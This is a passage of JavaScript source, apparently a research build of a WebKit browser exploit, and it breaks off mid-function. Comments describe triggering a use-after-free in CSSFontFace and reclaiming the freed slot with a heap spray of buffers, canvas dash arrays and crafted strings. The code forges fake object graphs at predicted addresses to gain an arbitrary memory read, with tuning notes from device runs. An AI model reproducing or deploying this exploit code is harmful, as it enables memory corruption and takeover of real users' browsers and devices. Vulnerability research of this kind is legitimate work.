//#region Constants
// Research fork 2026-12-06: 2000→1600. 1300 BROKE the UAF reclaim — zero
// LOAD_ENTERs across all 1300-face runs (trigger never fired; stuck at
// "trigger armed") because the spray no longer covers the freed CSSFontFace
// slot. 1600 is the proven reclaim point (221 LOAD_ENTERs). Popups are the
// cost; reclaim coverage wins.
const FACE_CARRIER_COUNT = 1600;
// String-index region [1414,1606] requires ≥1607 pairs — do NOT trim below
// that; the measured string indices run 1502-1579.
const STREAM_PAIR_COUNT = 1700;
const STRING_CHAR_COUNT = 60;
const HASH_TABLE_OFFSET = 28;
const HASH_TABLE_SIZE = 0x00400000;

const EARLY_STRING_INDEX = GEOMETRY.early_string_index;
const EARLY_DASH_INDEX = GEOMETRY.early_dash_index;
const WINNER_ANCHOR = GEOMETRY.winner_anchor;
const STAGE_BIAS_CELLS = GEOMETRY.stage_bias_cells;

const PAGE_SIZE = 0x4000;
const CHUNK_SIZE = 0x100000;
const MARKER_OFFSET = 40;

const FACE_REF_OFFSET = 0;
const PROPERTY_POINTER_OFFSET = 8;
const PROPERTY_TAG_OFFSET = 16;
const FAMILY_OFFSET = 24;
const RANGE_POINTER_OFFSET = 32;
const RANGE_CAPACITY_OFFSET = 40;
const RANGE_SIZE_OFFSET = 44;
const LOAD_BEHAVIOR_OFFSET = 64;
const SOURCE_POINTER_OFFSET = 72;
const SOURCE_CAPACITY_OFFSET = 80;
const SOURCE_SIZE_OFFSET = 84;
const TABLE_OFFSET = 88;
const OP_COUNT_OFFSET = 96;
const MAX_OP_OFFSET = 100;
const WRAPPER_OFFSET = 104;
const STATUS_OFFSET = 130;
const OVERRIDE_OFFSET = 135;
const ID_OFFSET = 168;

const PACK_NODE_A = 80;
const PACK_NODE_C = 104;
const PACK_NODE_V = 120;
const PACK_NODE_B = 136;
const PACK_REGION_END = 156;

const SPLIT_LEN = 16;
const SPLIT_FLAGS = 0x00100004;

const STAGE_MARKERS = [
  0x000a1101, 0x000a2202, 0x000a3303, 0x000a4404, 0x000a5505, 0x000a6606, 0x000a7707, 0x000a8808, 0x000a9909, 0x000aaa0a, 0x000abb0b, 0x000acc0c,
];
const STAGE_MARKERS_2 = [
  0x000f4454, 0x000f7757, 0x000f6656, 0x000f1151, 0x000f2252, 0x000f3353, 0x000f8858, 0x000f9959, 0x000faa5a, 0x000fbb5b, 0x000fcc5c, 0x000fdd5d,
];
const STAGE_NAMES = ['SV1', 'SC1', 'SA1', 'SV2', 'SC2', 'SA2', 'DV1', 'DC1', 'DA1', 'DV2', 'DC2', 'DA2'];

const BIT_BUFFER = new ArrayBuffer(8);
const BIT_U32 = new Uint32Array(BIT_BUFFER);
const BIT_F64 = new Float64Array(BIT_BUFFER);

const KEY_NONCE = (((Date.now() >>> 0) & 0x7ff) << 1) >>> 0;
const BASE0_LOW = 0x00000000;
const BASE0_HIGH = (0x00100000 + KEY_NONCE) >>> 0;
const HIT0_LOW = 0x00000000;
const HIT0_HIGH = (BASE0_HIGH + 1) >>> 0;
const BASE1_LOW = 0x00000000;
const BASE1_HIGH = 0x00400000;

const DASH = [
  float64_from_bits(BASE0_LOW, BASE0_HIGH),
  float64_from_bits(BASE1_LOW, BASE1_HIGH),
  0,
  0,
  float64_from_bits(BASE0_LOW, BASE0_HIGH),
  float64_from_bits(BASE1_LOW, BASE1_HIGH),
  0,
  0,
  0,
  0,
];
const FAKE_PROPERTIES = [float64_from_bits(0x00000100, 0x00100008), 0, 0, 0, 0, 0, 0, 0, 0, 0];

const BEACON_CAPACITY = 128;
//#endregion

//#region State
const carrier_views = new Array(FACE_CARRIER_COUNT);
const carrier_contexts = [];
const control_views = [];
const spray_strings = [];
let stage_strings = [];
const font_sets = [];

let carrier_fill = 0;
let probe_face = null;
let loaded_faces = null;
let target = null;
let winner = -1;
let winner_view = null;

let then_getter_fired = false;
let then_job_executed = false;
let resolved = false;
let scan_started = false;
let terminal = false;
let victim_table = 0;

let early_winner = -1;
let early_real_table = 0;
let early_wrapper = 0;
let early_plans = null;
let early_error = '';
let early_bounds_fail = false;

let early_string_index = EARLY_STRING_INDEX;
let early_dash_index = EARLY_DASH_INDEX;

const BEACON_TAGS = new Array(BEACON_CAPACITY);
const BEACON_DATA = new Array(BEACON_CAPACITY);
let beacon_count = 0;

const tchars = new Array(STRING_CHAR_COUNT);
for (let i = 0; i < STRING_CHAR_COUNT; i++) tchars[i] = expected_char(i, 0);

let started = false;
let resolve_userland = undefined;
const userland_done = new Promise((resolve) => {
  resolve_userland = resolve;
});
//#endregion

//#region Bytes

function float64_from_bits(lo, hi) {
  BIT_U32[0] = lo >>> 0;
  BIT_U32[1] = hi >>> 0;
  return BIT_F64[0];
}
function float64_bits(x) {
  BIT_F64[0] = x;
  return { lo: BIT_U32[0] >>> 0, hi: BIT_U32[1] >>> 0 };
}
function bits_match(b, lo, hi) {
  return b.lo === lo >>> 0 && b.hi === hi >>> 0;
}
function bucket_ok(b) {
  return bits_match(b, 0, 0) || b.hi === 0x00000010;
}
function hex32(x) {
  return ('00000000' + (x >>> 0).toString(16)).slice(-8);
}

function put32(v, off, x) {
  for (let j = 0; j < 4; j++) v[off + j] = (x >>> (8 * j)) & 255;
}
function put64(v, off, x) {
  for (let j = 0; j < 8; j++) v[off + j] = Math.floor(x / Math.pow(256, j)) % 256;
}
function read_uint32(v, off) {
  return (v[off] | (v[off + 1] << 8) | (v[off + 2] << 16) | (v[off + 3] << 24)) >>> 0;
}
function read_qword(v, off) {
  return read_uint32(v, off) + read_uint32(v, off + 4) * 4294967296;
}
function has_non_zero(v, off) {
  for (let j = 0; j < 8; j++) if (v[off + j] !== 0) return true;
  return false;
}
function hex_qword(v, off) {
  let s = '';
  for (let j = 7; j >= 0; j--) s += ('00' + v[off + j].toString(16)).slice(-2);
  return '0x' + s;
}
function hex64(x) {
  let s = '';
  for (let j = 7; j >= 0; j--) {
    const b = Math.floor(x / Math.pow(256, j)) % 256;
    s += ('00' + b.toString(16)).slice(-2);
  }
  return s;
}

function ptr_at(v, i) {
  if (i < 0 || i + 7 >= v.length || v[i + 4] !== 0x10 || v[i + 5] || v[i + 6] || v[i + 7]) return false;
  return (v[i] | v[i + 1] | v[i + 2] | v[i + 3]) !== 0;
}
function ptr_at_string(s, i) {
  if (i < 0 || i + 7 >= s.length || s.charCodeAt(i + 4) !== 0x10 || s.charCodeAt(i + 5) || s.charCodeAt(i + 6) || s.charCodeAt(i + 7)) return false;
  return (s.charCodeAt(i) | s.charCodeAt(i + 1) | s.charCodeAt(i + 2) | s.charCodeAt(i + 3)) !== 0;
}
function bytes8_string(s, i) {
  let out = '';
  for (let j = 7; j >= 0; j--) out += ('00' + s.charCodeAt(i + j).toString(16)).slice(-2);
  return '0x' + out;
}

function string_bytes(s) {
  const a = new Array(STRING_CHAR_COUNT);
  for (let i = 0; i < STRING_CHAR_COUNT; i++) a[i] = s.charCodeAt(i) & 255;
  return a;
}
function bytes_equal(a, b) {
  if (!a || !b || a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}
function hex_bytes(a) {
  let s = '';
  for (let i = 0; i < a.length; i++) s += ('00' + (a[i] & 255).toString(16)).slice(-2);
  return s;
}

function snapshot_carrier() {
  const a = new Array(winner_view.length);
  for (let i = 0; i < a.length; i++) a[i] = winner_view[i];
  return a;
}
function restore_carrier(a) {
  for (let i = 0; i < a.length; i++) winner_view[i] = a[i];
}
function carrier_matches(a) {
  if (!a || a.length !== winner_view.length) return false;
  for (let i = 0; i < a.length; i++) if (winner_view[i] !== a[i]) return false;
  return true;
}

function is_heap_pointer(x) {
  // Research fork 2026-12-06: 48MB→64MB window — heap grew post-reboot,
  // pointers now land up to 0x10032f… and beyond.
  return x >= 0x1000000000 && x < 0x1004000000 && x % 8 === 0;
}

function is_module_base(x) {
  return x >= 0x800000000 && x < 0x900000000 && x % 0x4000 === 0;
}

//#endregion

//#region Geometry
function page_base_of(x) {
  return x - (x % 0x4000);
}
function make_phase_plan(branch, page0, idx) {
  const dash_phase = branch === 'dash';
  const ordinal = (dash_phase ? 1 + 2 * (STREAM_PAIR_COUNT - idx) : 2 + 2 * (STREAM_PAIR_COUNT - idx)) + STAGE_BIAS_CELLS;
  const page_steps = Math.floor(ordinal / 204),
    next_slot = ordinal % 204;
  const alloc_base = page0 - page_steps * PAGE_SIZE + next_slot * 80;
  const graph_skip = dash_phase ? 6 : 0,
    graph_base = alloc_base + graph_skip * 80;
  const bases = [],
    payloads = [],
    all_bases = [];
  for (let i = 0; i < 6; i++) {
    bases.push(graph_base + i * 80);
    payloads.push(graph_base + i * 80 + 20);
  }
  for (let i = 0; i < 12; i++) all_bases.push(alloc_base + i * 80);
  return {
    branch: branch,
    cal_index: idx,
    winner: -1,
    victim_table: 0,
    wrapper: 0,
    all_chars: null,
    page0: page0,
    slot0: page0 + 0xa0,
    ordinal: ordinal,
    page_steps: page_steps,
    next_slot: next_slot,
    alloc_base: alloc_base,
    graph_skip: graph_skip,
    bases: bases,
    payloads: payloads,
    all_bases: all_bases,
    packed_properties: page0 + 0xa0 + (dash_phase ? 0x280 : 0x2d0),
    packed_source: page0 + 0xa0 + (dash_phase ? 0x320 : 0x370),
  };
}
function same_phase_plan(a, b) {
  if (
    !a ||
    !b ||
    a.branch !== b.branch ||
    a.cal_index !== b.cal_index ||
    a.page0 !== b.page0 ||
    a.slot0 !== b.slot0 ||
    a.ordinal !== b.ordinal ||
    a.page_steps !== b.page_steps ||
    a.next_slot !== b.next_slot ||
    a.alloc_base !== b.alloc_base ||
    a.graph_skip !== b.graph_skip ||
    a.packed_properties !== b.packed_properties ||
    a.packed_source !== b.packed_source
  )
    return false;
  for (let i = 0; i < 6; i++) if (a.bases[i] !== b.bases[i] || a.payloads[i] !== b.payloads[i]) return false;
  for (let i = 0; i < 12; i++) if (a.all_bases[i] !== b.all_bases[i]) return false;
  return true;
}

//#endregion

//#region Encoders
function split_tail_dash(target_ptr) {
  const lo = Math.floor(target_ptr % 4294967296) >>> 0,
    hi = Math.floor(target_ptr / 4294967296) >>> 0;
  const q0 = float64_from_bits(SPLIT_LEN, lo),
    q1 = float64_from_bits(hi, SPLIT_FLAGS);
  if (
    !(q0 > 0) ||
    !(q1 > 0) ||
    !isFinite(q0) ||
    !isFinite(q1) ||
    !bits_match(float64_bits(q0), SPLIT_LEN, lo) ||
    !bits_match(float64_bits(q1), hi, SPLIT_FLAGS)
  )
    return null;
  return [q0, q1, 0, 0, 0, 0, 0, 0, 0, 0];
}
function exact_split_tail(a, target_ptr) {
  if (!a || a.length !== 10) return false;
  const lo = Math.floor(target_ptr % 4294967296) >>> 0,
    hi = Math.floor(target_ptr / 4294967296) >>> 0;
  if (!bits_match(float64_bits(a[0]), SPLIT_LEN, lo) || !bits_match(float64_bits(a[1]), hi, SPLIT_FLAGS)) return false;
  for (let i = 2; i < 10; i++) if (!bits_match(float64_bits(a[i]), 0, 0)) return false;
  return true;
}

function blank_stage(marker, marker2, tag) {
  const a = new Array(STRING_CHAR_COUNT);
  for (let i = 0; i < STRING_CHAR_COUNT; i++) a[i] = 0;
  put32(a, MARKER_OFFSET, marker);
  put32(a, MARKER_OFFSET + 4, marker);
  put32(a, MARKER_OFFSET + 8, marker2);
  put32(a, MARKER_OFFSET + 12, marker2);
  put32(a, 56, tag >>> 0);
  return a;
}
function graph_v_chars(BP, mi) {
  const a = blank_stage(STAGE_MARKERS[mi], STAGE_MARKERS_2[mi], 0x52560032 + mi);
  put32(a, 0, 0x100);
  put32(a, 4, 20);
  put64(a, 8, BP);
  return a;
}
function graph_c_chars(VP, mi) {
  const a = blank_stage(STAGE_MARKERS[mi], STAGE_MARKERS_2[mi], 0x52430033 + mi);
  put32(a, 0, 0x74);
  put64(a, 8, VP);
  return a;
}
function graph_a_chars(CP, mi) {
  const a = blank_stage(STAGE_MARKERS[mi], STAGE_MARKERS_2[mi], 0x52410034 + mi);
  put32(a, 0, 0x100);
  put32(a, 4, 0x00100008);
  put64(a, 8, CP);
  put32(a, 16, 4);
  put32(a, 20, 1);
  return a;
}
// Research fork 2026-12-07: SECOND-SLOT nodes. A stage string is 60 chars:
// node at 0..24, marker at 40..56, tag at 56. Cells whose primary node is
// 16 bytes (V or C) leave chars 16..40 unused — room for one more 24-byte A
// or 16-byte C at char offset 16. Same encodings as graph_{a,c}_chars, only
// the address inside the string differs. Used for the +1-shift bootstrap
// graph (see run_preplaced_graph); the primary nodes are byte-identical to
// the original chain, so the shift-0 path is unchanged.
function slot1_a_chars(a, CP) {
  put32(a, 16, 0x100);
  put32(a, 20, 0x00100008);
  put64(a, 24, CP);
  put32(a, 32, 4);
  put32(a, 36, 1);
  return a;
}
function slot1_c_chars(a, VP) {
  put32(a, 16, 0x74);
  put64(a, 24, VP);
  return a;
}
// Research fork 2026-12-07: PAGE-RELATIVE BOOTSTRAP GRAPH (dash mode).
//
// WHY. The bootstrap read walks A -> C -> V through the STAGE STRINGS, so it
// only works when those 12 strings land exactly where make_phase_plan()
// predicts. host.log 2026-12-07: 7/7 instrumented runs failed the marker
// validation at the first marker with no match within ±3 pair steps, i.e.
// the strings were an odd number of cells or >6 cells away from the model
// (the old candidate scan steps 2 cells at a time, so an odd shift can never
// match). The pre-edit log shows the same verdict in 4 of its last 10
// verdicted runs, so the placement is heap-state dependent, not stable.
//
// WHAT. FAKE_PROPERTIES already puts the A-node header {0x100, 0x00100008}
// in the properties context's own dash buffer, and the B node already lives
// in the source context's buffer — both at page0-relative addresses that
// the calibration measures and that never drifted in the old log. This
// encoder puts C and V into the SAME buffer as A, so every pointer of the
// graph is page0-relative:
//   double 0      A {0x100, 0x00100008}      (byte-identical to FAKE[0])
//   double 1      A -> C                    (= P + 24)
//   double 2      A {4, 1}                  (same words as graph_a_chars)
//   double 3      C {0x74, 0}               (same words as graph_c_chars)
//   double 4      C -> V                    (= P + 40)
//   double 5      V {0x100, 20}             (same words as graph_v_chars)
//   double 6      V -> B                    (= packed_source - 4)
//   double 7      address-proof marker      (oracle-testable, see below)
//   double 8, 9   unused (0)
// Doubles 2, 3 and 5 are SUBNORMAL (exponent field 0). Every double that
// the chain has proven on this device so far was normal (exponent 0x001 or
// more), so subnormal survival is probed first (DASH_PROBE) and dash mode is
// only entered when the probe round-trips bit-exact.
//
// SAFETY. Nothing in the graph is dereferenced before (a) getLineDash has
// confirmed the buffer's content bit-exact and (b) the range oracle has
// confirmed that the proof marker is at the MODELLED address — an 8-byte
// read through WebKit, same primitive the marker validation already uses.
// If either fails, the run falls back to the stage-string path.

const DASH_PROOF_FROM = 0x000a7707; // code point U+A7707 (valid scalar)
const DASH_PROOF_TO = 0x0010f808; // code point U+10F808; as a high dword it makes the double NORMAL
// A pointer stored AS BITS in a dash double (same encoding as split_tail_dash:
// {lo32, hi32}). 0x00000010_xxxxxxxx has exponent field 0 → subnormal.
function ptr_double(x) {
  return float64_from_bits(Math.floor(x % 4294967296) >>> 0, Math.floor(x / 4294967296) >>> 0);
}
function dash_graph_words(P, BP) {
  return [
    float64_from_bits(0x00000100, 0x00100008),
    ptr_double(P + 24),
    // {capacity, size}. The stage strings use {4, 1} (a real object's
    // header: inline capacity 4, one entry). Capacity is only consulted when
    // WebKit APPENDS to the vector, never by a lookup, and nothing appends
    // while the graph is installed. 0x00100104 is chosen so the 4-byte oracle
    // windows over the C→V pointer (P+10, P+11) are non-empty ranges — see
    // dash_graph_proven. Size stays 1.
    float64_from_bits(0x00100104, 1),
    float64_from_bits(0x74, 0),
    ptr_double(P + 40),
    float64_from_bits(0x100, 20),
    ptr_double(BP),
    float64_from_bits(DASH_PROOF_FROM, DASH_PROOF_TO),
    0,
    0,
  ];
}
// Installed BEFORE the face is registered: an empty A (count 0, exactly what
// font_sets[2].add() has always seen), with the three subnormal words and the
// proof marker parked in the unused doubles.
const DASH_PROBE = [
  float64_from_bits(0x00000100, 0x00100008),
  0,
  0,
  float64_from_bits(0x74, 0x78), // subnormal, and oracle-testable as a range
  0,
  float64_from_bits(0x100, 0x120), // subnormal, oracle-testable as a range
  0,
  float64_from_bits(DASH_PROOF_FROM, DASH_PROOF_TO),
  0,
  0,
];
// DEVICE FACT (batch #3, 9/9 runs: DASH_MEMSUB js=1|mem=1|rb=0): this console
// keeps subnormal doubles intact in the dash buffer's MEMORY and zeroes
// them only when getLineDash hands them back as JS numbers. So the graph is
// installed blind and verified through the range oracle (memory), never
// through getLineDash.
//
// Oracle vocabulary — the 8 bytes at `ptr` are the range [from, to]:
//   from_is(ptr, v): u32[ptr] == v exactly   (v inside, v-1 outside)
//   to_is(ptr, v):   u32[ptr+4] == v exactly (v inside, v+1 outside)
//   exact(ptr, v):  both dwords == v
// v, v±1 must be valid code points (<= 0x10FFFF).

// Address of a lattice cell counted backwards from page0 (ordinal 0 = first
// cell of page0's page; 204 cells of 80 bytes per 16KB page, pages descend).
function lattice_cell(page0, ordinal) {
  return page0 - Math.floor(ordinal / 204) * PAGE_SIZE + (ordinal % 204) * 80;
}
// Same plan, stage cells moved by k lattice CELLS (not pair steps).
function shift_plan(plan, k) {
  const out = make_phase_plan(plan.branch, plan.page0, plan.cal_index);
  // carry the identity fields the derived plan was given (make_phase_plan
  // leaves them as placeholders)
  out.winner = plan.winner;
  out.victim_table = plan.victim_table;
  out.wrapper = plan.wrapper;
  out.all_chars = plan.all_chars;
  const o = plan.ordinal + k;
  out.ordinal = o;
  out.page_steps = Math.floor(o / 204);
  out.next_slot = o % 204;
  out.alloc_base = lattice_cell(plan.page0, o);
  out.cell_shift = (plan.cell_shift || 0) + k;
  for (let i = 0; i < 6; i++) {
    out.bases[i] = out.alloc_base + (out.graph_skip + i) * 80;
    out.payloads[i] = out.bases[i] + 20;
  }
  for (let i = 0; i < 12; i++) out.all_bases[i] = out.alloc_base + i * 80;
  return out;
}
// Research fork 2026-12-07: WHERE THE STAGE STRINGS REALLY LAND (device).
//
// MARKER_SCAN on 22 stage runs of the v2 build: the 12 stage strings are
// always contiguous, but offset from make_phase_plan's model by a number of
// CELLS that depends on the winner index — no exception in that batch:
//     winner 41        → 7 cells further (later) than the model
//     winner 11 / 12   → 8 cells further
//     every other winner seen (27, 37, 39, 43) → 1 cell nearer
// All three are odd or > 6, which is why the old pair scan (2 cells per
// step, ±3) reported mi=0|match=none on every run.
// Batch #3 (v3): 41 and 12 exact (5 successes); winner 37 had moved ONE MORE
// cell (now 2 nearer, 4/4). The default is 2 since v4. Offsets move when the
// then-job code changes — which is why v4 makes the dash-array graph the
// primary path (it does not depend on the strings at all).
// The baked graph does not care WHY — it only has to be baked for the real
// offset, and the winner index is known at baking time. Any remaining
// offset is measured at read time by the cell scan (k_rel).
// CAUTION: an empirical table. It was measured for one build of the
// then-job; MARKER_SCAN (cell=…, read time) verifies it on every run.
function stage_bake_shift(w) {
  return w === 41 ? -7 : w === 11 || w === 12 ? -8 : 2;
}

function only_v_cached_bit_changed(before, after) {
  if (!before || !after || before.length !== STRING_CHAR_COUNT || after.length !== STRING_CHAR_COUNT) return false;
  for (let i = 0; i < STRING_CHAR_COUNT; i++) {
    let want = before[i];
    if (i === 4) want |= 0x80;
    if (after[i] !== want) return false;
  }
  return true;
}

function decode_css_string(sv) {
  const out = [];
  const n = sv.length;
  if (n < 2 || sv.charCodeAt(0) !== 34 || sv.charCodeAt(n - 1) !== 34) return null;
  let i = 1;
  while (i < n - 1) {
    let c = sv.charCodeAt(i++);
    if (c !== 92) {
      out.push(c & 255);
      continue;
    }
    if (i >= n - 1) return null;
    c = sv.charCodeAt(i);
    let v = 0,
      k = 0;
    while (i < n - 1 && k < 6) {
      c = sv.charCodeAt(i);
      const d = c >= 48 && c <= 57 ? c - 48 : c >= 65 && c <= 70 ? c - 55 : c >= 97 && c <= 102 ? c - 87 : -1;
      if (d < 0) break;
      v = v * 16 + d;
      i++;
      k++;
    }
    if (k) {
      if (i < n - 1) {
        c = sv.charCodeAt(i);
        if (c === 32 || c === 9 || c === 10 || c === 12 || c === 13) i++;
      }
      out.push(v & 255);
    } else out.push(sv.charCodeAt(i++) & 255);
  }
  return out;
}
function scalar_string(cp) {
  return cp <= 0xffff ? String.fromCharCode(cp) : String.fromCharCode(0xd800 + ((cp - 0x10000) >>> 10), 0xdc00 + ((cp - 0x10000) & 0x3ff));
}
function exact_fake_properties(a) {
  if (!a || a.length !== 10 || !bits_match(float64_bits(a[0]), 0x00000100, 0x00100008)) return false;
  for (let i = 1; i < 10; i++) if (!bits_match(float64_bits(a[i]), 0, 0)) return false;
  return true;
}

function pack_read_graph(base, address, length) {
  for (let i = PACK_NODE_A; i < PACK_REGION_END; ++i) winner_view[i] = 0;
  put32(winner_view, PACK_NODE_A, 0x100);
  put32(winner_view, PACK_NODE_A + 4, 0x00100008);
  put64(winner_view, PACK_NODE_A + 8, base + PACK_NODE_C);
  put32(winner_view, PACK_NODE_A + 16, 4);
  put32(winner_view, PACK_NODE_A + 20, 1);
  put32(winner_view, PACK_NODE_C, 0x74);
  put64(winner_view, PACK_NODE_C + 8, base + PACK_NODE_V);
  put32(winner_view, PACK_NODE_V, 0x100);
  put32(winner_view, PACK_NODE_V + 4, 20);
  put64(winner_view, PACK_NODE_V + 8, base + PACK_NODE_B);
  put32(winner_view, PACK_NODE_B, 0x01000100);
  put32(winner_view, PACK_NODE_B + 4, length);
  put64(winner_view, PACK_NODE_B + 8, address);
  put32(winner_view, PACK_NODE_B + 16, 0x00100004);
  put64(winner_view, PROPERTY_POINTER_OFFSET, base + PACK_NODE_A);
  put64(winner_view, PROPERTY_TAG_OFFSET, 0);
}
function exact_packed_graph(base, target_ptr, length = 16) {
  return (
    read_uint32(winner_view, PACK_NODE_A) === 0x100 &&
    read_uint32(winner_view, PACK_NODE_A + 4) === 0x00100008 &&
    read_qword(winner_view, PACK_NODE_A + 8) === base + PACK_NODE_C &&
    read_uint32(winner_view, PACK_NODE_A + 16) === 4 &&
    read_uint32(winner_view, PACK_NODE_A + 20) === 1 &&
    read_uint32(winner_view, PACK_NODE_C) === 0x74 &&
    read_qword(winner_view, PACK_NODE_C + 8) === base + PACK_NODE_V &&
    read_uint32(winner_view, PACK_NODE_V) === 0x100 &&
    read_uint32(winner_view, PACK_NODE_V + 4) === 20 &&
    read_qword(winner_view, PACK_NODE_V + 8) === base + PACK_NODE_B &&
    read_uint32(winner_view, PACK_NODE_B) === 0x01000100 &&
    read_uint32(winner_view, PACK_NODE_B + 4) === length &&
    read_qword(winner_view, PACK_NODE_B + 8) === target_ptr &&
    read_uint32(winner_view, PACK_NODE_B + 16) === 0x00100004 &&
    read_qword(winner_view, PROPERTY_POINTER_OFFSET) === base + PACK_NODE_A
  );
}
function only_packed_v_cached_bit_changed(before, after) {
  if (!before || !after || before.length !== after.length) return false;
  for (let i = 0; i < before.length; i++) {
    let want = before[i];
    if (i === PACK_NODE_V + 4) want |= 0x80;
    if (after[i] !== want) return false;
  }
  return true;
}

function clear_ranges() {
  put64(winner_view, RANGE_POINTER_OFFSET, 0);
  put32(winner_view, RANGE_CAPACITY_OFFSET, 0);
  put32(winner_view, RANGE_SIZE_OFFSET, 0);
}
function clear_sources() {
  put64(winner_view, SOURCE_POINTER_OFFSET, 0);
  put32(winner_view, SOURCE_CAPACITY_OFFSET, 0);
  put32(winner_view, SOURCE_SIZE_OFFSET, 0);
}
function clear_clients() {
  put64(winner_view, TABLE_OFFSET, 0);
  put32(winner_view, OP_COUNT_OFFSET, 0);
  put32(winner_view, MAX_OP_OFFSET, 512);
}
function configure_map_face(DP) {
  put32(winner_view, FACE_REF_OFFSET, 0x100);
  put64(winner_view, PROPERTY_POINTER_OFFSET, DP);
  put64(winner_view, PROPERTY_TAG_OFFSET, 0);
  put64(winner_view, FAMILY_OFFSET, 0);
  clear_ranges();
  clear_sources();
  clear_clients();
  winner_view[LOAD_BEHAVIOR_OFFSET] = 0;
  winner_view[STATUS_OFFSET] = 0;
  winner_view[OVERRIDE_OFFSET] = 0;
}
function range_exact(font, q, ptr) {
  put64(winner_view, RANGE_POINTER_OFFSET, ptr);
  put32(winner_view, RANGE_CAPACITY_OFFSET, 1);
  put32(winner_view, RANGE_SIZE_OFFSET, 1);
  return font_sets[2].check(font, q.hit) === false && font_sets[2].check(font, q.lo) === true && font_sets[2].check(font, q.hi) === true;
}

//#endregion

//#region Primitive
function expected_char(c, id) {
  const m = c % 32;
  let v = m === 4 || m === 13 ? 1 : 0;
  if (c >= HASH_TABLE_OFFSET - 16 && c <= HASH_TABLE_OFFSET + 7) v = 0;
  if (c === HASH_TABLE_OFFSET - 2) v = 0x40;
  if (c === 55) v = id & 0xff;
  if (c === 56) v = 2;
  if (c >= 57 && c <= 59) v = 0;
  return v;
}
function make_string(id) {
  tchars[55] = id & 0xff;
  spray_strings.push(String.fromCharCode.apply(null, tchars));
}
function find_string_ptr() {
  const hits = [];
  for (let i = 0; i < spray_strings.length && hits.length < 3; i++) {
    const s = spray_strings[i];
    for (let j = 0; j + 7 < STRING_CHAR_COUNT; j++)
      if (ptr_at_string(s, j)) {
        hits.push({ idx: i, off: j, val: bytes8_string(s, j) });
        break;
      }
  }
  return hits;
}
function strings_valid() {
  for (let i = 0; i < spray_strings.length; i++) {
    for (let c = 0; c < STRING_CHAR_COUNT; c++) {
      const exp = expected_char(c, i);
      if (spray_strings[i].charCodeAt(c) !== exp) return { ok: false, idx: i, off: c, got: spray_strings[i].charCodeAt(c), expected: exp };
    }
  }
  return { ok: true };
}
function snapshot_strings() {
  const out = new Array(spray_strings.length * STRING_CHAR_COUNT);
  let p = 0;
  for (let i = 0; i < spray_strings.length; i++) for (let c = 0; c < STRING_CHAR_COUNT; c++) out[p++] = spray_strings[i].charCodeAt(c) & 255;
  return out;
}
function string_delta(before, after) {
  if (!before || !after || before.length !== after.length) return { ok: false, hits: [], why: 'length' };
  const changed = [];
  for (let i = 0; i < spray_strings.length; i++) {
    let diff = false;
    const base = i * STRING_CHAR_COUNT;
    for (let c = 0; c < STRING_CHAR_COUNT; c++)
      if (before[base + c] !== after[base + c]) {
        diff = true;
        break;
      }
    if (diff) changed.push(i);
  }
  if (changed.length === 0) return { ok: true, hits: [] };
  if (changed.length !== 1) return { ok: false, hits: [], why: 'changed-' + changed.length };
  const hits = find_string_ptr();
  if (hits.length !== 1 || hits[0].idx !== changed[0]) return { ok: false, hits: hits, why: 'pointer-count' };
  const h = hits[0],
    b = h.idx * STRING_CHAR_COUNT,
    o = h.off;
  if (o < 16 || o + 7 >= STRING_CHAR_COUNT) return { ok: false, hits: hits, why: 'offset' };
  for (let z = 0; z < 8; z++) if (before[b + o + z] !== 0) return { ok: false, hits: hits, why: 'bucket-pre' };
  if (read_uint32(after, b + o - 16) !== read_uint32(before, b + o - 16)) return { ok: false, hits: hits, why: 'deleted' };
  if (read_uint32(after, b + o - 12) !== (read_uint32(before, b + o - 12) + 1) >>> 0) return { ok: false, hits: hits, why: 'keycount' };
  if (read_uint32(after, b + o - 8) !== read_uint32(before, b + o - 8)) return { ok: false, hits: hits, why: 'mask' };
  if (read_uint32(after, b + o - 4) !== read_uint32(before, b + o - 4)) return { ok: false, hits: hits, why: 'size' };
  for (let c = 0; c < STRING_CHAR_COUNT; c++)
    if (!((c >= o - 12 && c <= o - 9) || (c >= o && c <= o + 7)) && before[b + c] !== after[b + c])
      return { ok: false, hits: hits, why: 'extra-' + c };
  return { ok: true, hits: hits };
}

function make_face_carrier(id) {
  const ab = new ArrayBuffer(192),
    v = new Uint8Array(ab);
  put32(v, MAX_OP_OFFSET, 512);
  v[STATUS_OFFSET] = 3;
  put32(v, ID_OFFSET, (0x63000000 + id) >>> 0);
  carrier_views[carrier_fill] = v;
  carrier_fill++;
}

function init_fontface() {
  for (let pg = 0; pg < STREAM_PAIR_COUNT; pg++) {
    const canvas = document.createElement('canvas');
    canvas.width = 0;
    canvas.height = 0;
    const context = canvas.getContext('2d');
    if (!context) {
      verdict('NO_CARRIER_CONTEXT|idx=' + pg, 'fail');
      return false;
    }
    if (context.getLineDash().length !== 0 || context.lineWidth !== 1) {
      verdict('BAD_EMPTY_CARRIER|idx=' + pg, 'fail');
      return false;
    }
    context.save();
    context.lineWidth = 2;
    context.restore();
    if (context.lineWidth !== 1 || context.getLineDash().length !== 0) {
      verdict('BAD_PREGROWN_CARRIER|idx=' + pg, 'fail');
      return false;
    }
    context.setLineDash(DASH);
    carrier_contexts.push(context);
  }

  for (let q = 0; q < 8; q++) {
    const control = new Uint8Array(new ArrayBuffer(192));
    put32(control, MAX_OP_OFFSET, 512);
    control[STATUS_OFFSET] = 3;
    control_views.push(control);
  }
  if (!controls_valid()) {
    verdict('INVALID_CONTROL_SETUP', 'fail');
    return false;
  }
  try {
    font_sets.push(new FontFaceSet([]));
    font_sets.push(new FontFaceSet([]));
    font_sets.push(new FontFaceSet([]));
  } catch (es) {
    verdict('PREBUILD_SET_EXCEPTION|' + es.name, 'fail');
    return false;
  }

  probe_face = new FontFace('a', 'local(Helvetica)', { unicodeRange: 'U+0041' });
  document.fonts.add(probe_face);
  const style_element = document.createElement('style');
  style_element.textContent = '@font-face{font-family:x;src:local(Arial);unicode-range:U+0042;}';
  document.head.appendChild(style_element);
  void probe_face.loaded;
  beacon(
    'BOOT',
    `rev=packed-winnerview-self-read1|arm=trigger|pairs=${STREAM_PAIR_COUNT}|faceSpray=${FACE_CARRIER_COUNT}|backend=classic-bmalloc|earlyStringIdx=${EARLY_STRING_INDEX}|earlyDashIdx=${EARLY_DASH_INDEX}|stageBiasCells=${STAGE_BIAS_CELLS}|keyNonce=0x${hex32(BASE0_HIGH)}`,
  );
  beacon(
    'SETUP',
